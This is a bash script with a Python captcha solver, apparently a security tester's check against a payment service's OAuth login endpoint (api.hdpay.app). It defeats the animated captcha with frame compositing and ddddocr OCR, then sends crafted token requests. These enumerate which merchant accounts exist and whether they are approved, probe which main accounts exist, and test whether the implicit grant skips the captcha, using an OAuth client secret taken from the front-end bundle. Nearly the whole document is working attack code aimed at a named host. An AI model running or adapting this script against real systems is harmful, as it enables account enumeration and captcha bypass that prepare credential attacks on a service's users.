#!/usr/bin/env bash
# HDPay Member-Auth (/9991b68) OAuth 口令登录 —— 商户账号/审批状态枚举 + implicit 免图形码 对照脚本
# 用法: HOST=api.hdpay.app NS=/9991b68 BASIC=<base64(client_id:client_secret)> ./enum.sh 13888888889 13900000000
# 需配合 ddddocr 求解 /captcha 的 4 帧 GIF（见文末 python 片段）

set -u
HOST="${HOST:-api.hdpay.app}"
NS="${NS:-/9991b68}"
BASIC="${BASIC:?取前端 bundle 里的 OAuth client（见 kb#39485），不要写死在脚本里}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
CURL="curl -s --noproxy * -A $UA"

# ---------- 0) 阴性对照：随机路径必须 401，否则是代理/边缘页 ----------
code=$($CURL -o /dev/null -w '%{http_code}' "https://$HOST$NS/zzz-not-exist-123")
echo "[ctr] GET /zzz-not-exist-123 -> $code (期望 401)"
[ "$code" = "401" ] || { echo "!! 通道异常，先排除代理/挑战页"; exit 1; }

# ---------- 1) 取图形码（password 分支必需；key 由调用方自定） ----------
UUID=$(cat /proc/sys/kernel/random/uuid)
$CURL -o /tmp/cap.gif "https://$HOST$NS/captcha?key=$UUID"
OCR=$(python3 - "$UUID" <<'PY'
import sys, io
from PIL import Image
import ddddocr
# 4 帧动画：取最暗合成（逐像素取 min），单帧直接 OCR 命中率低
im = Image.open('/tmp/cap.gif')
frames = []
try:
    while True:
        frames.append(im.convert('L').copy()); im.seek(im.tell()+1)
except EOFError:
    pass
if not frames:
    print(''); sys.exit()
base = frames[0]
for f in frames[1:]:
    base = Image.composite(f, base, f.point(lambda p: 255 if p < 128 else 0))
buf = io.BytesIO(); base.save(buf, 'PNG')
print(ddddocr.DdddOcr(show_ad=False).classification(buf.getvalue()))
PY
)
echo "[cap] key=$UUID code=$OCR"

# ---------- 2) 两态对比：枚举账号 + 审批状态 ----------
PASS=$(printf 'x' | sha256sum | cut -c1-20)      # 前端口径：sha256(明文) 取前 20 位
for U in "$@"; do
  R=$($CURL -X POST "https://$HOST$NS/oauth/token" \
        -H "Authorization: Basic $BASIC" \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        --data "grant_type=password&username=$U&password=$PASS&scope=all&key=$UUID&code=$OCR")
  echo "[pw]  $U -> $R"
done

# ---------- 3) 子账号分支：主账号存在性 ----------
for M in 13888888888 1 admin; do
  R=$($CURL -X POST "https://$HOST$NS/oauth/token" \
        -H "Authorization: Basic $BASIC" \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        --data "grant_type=password&login_type=sub&mainAccount=$M&username=x&password=x&scope=all&key=$UUID&code=$OCR")
  echo "[sub] $M -> $R"
done

# ---------- 4) 图形码策略对照 ----------
echo -n "[cap-policy] password 无key/code -> "
$CURL -X POST "https://$HOST$NS/oauth/token" -H "Authorization: Basic $BASIC" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "grant_type=password&username=13888888888&password=x&scope=all"; echo
echo -n "[cap-policy] implicit 无key/code -> "
$CURL -X POST "https://$HOST$NS/oauth/token" -H "Authorization: Basic $BASIC" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "grant_type=implicit&username=13888888888&password=x&scope=all"; echo

# 判据：
#  「该商户未审核，请联系管理员！」= 账号存在于商户表但未审批
#  「用户名或密码错误」            = 不存在 或 已审核且口令错
#  「该主账号未审核，请联系管理员！」 / 「无效主账号！」 = 主账号存在性 oracle
#  implicit 不要求图形码、也不暴露审批状态 → 策略不一致（但空账号同文案，不能据此宣称可认证）
# 证伪：若已知存在且未审核的账号返回「用户名或密码错误」，或不存在账号返回「该商户未审核」，本条不成立。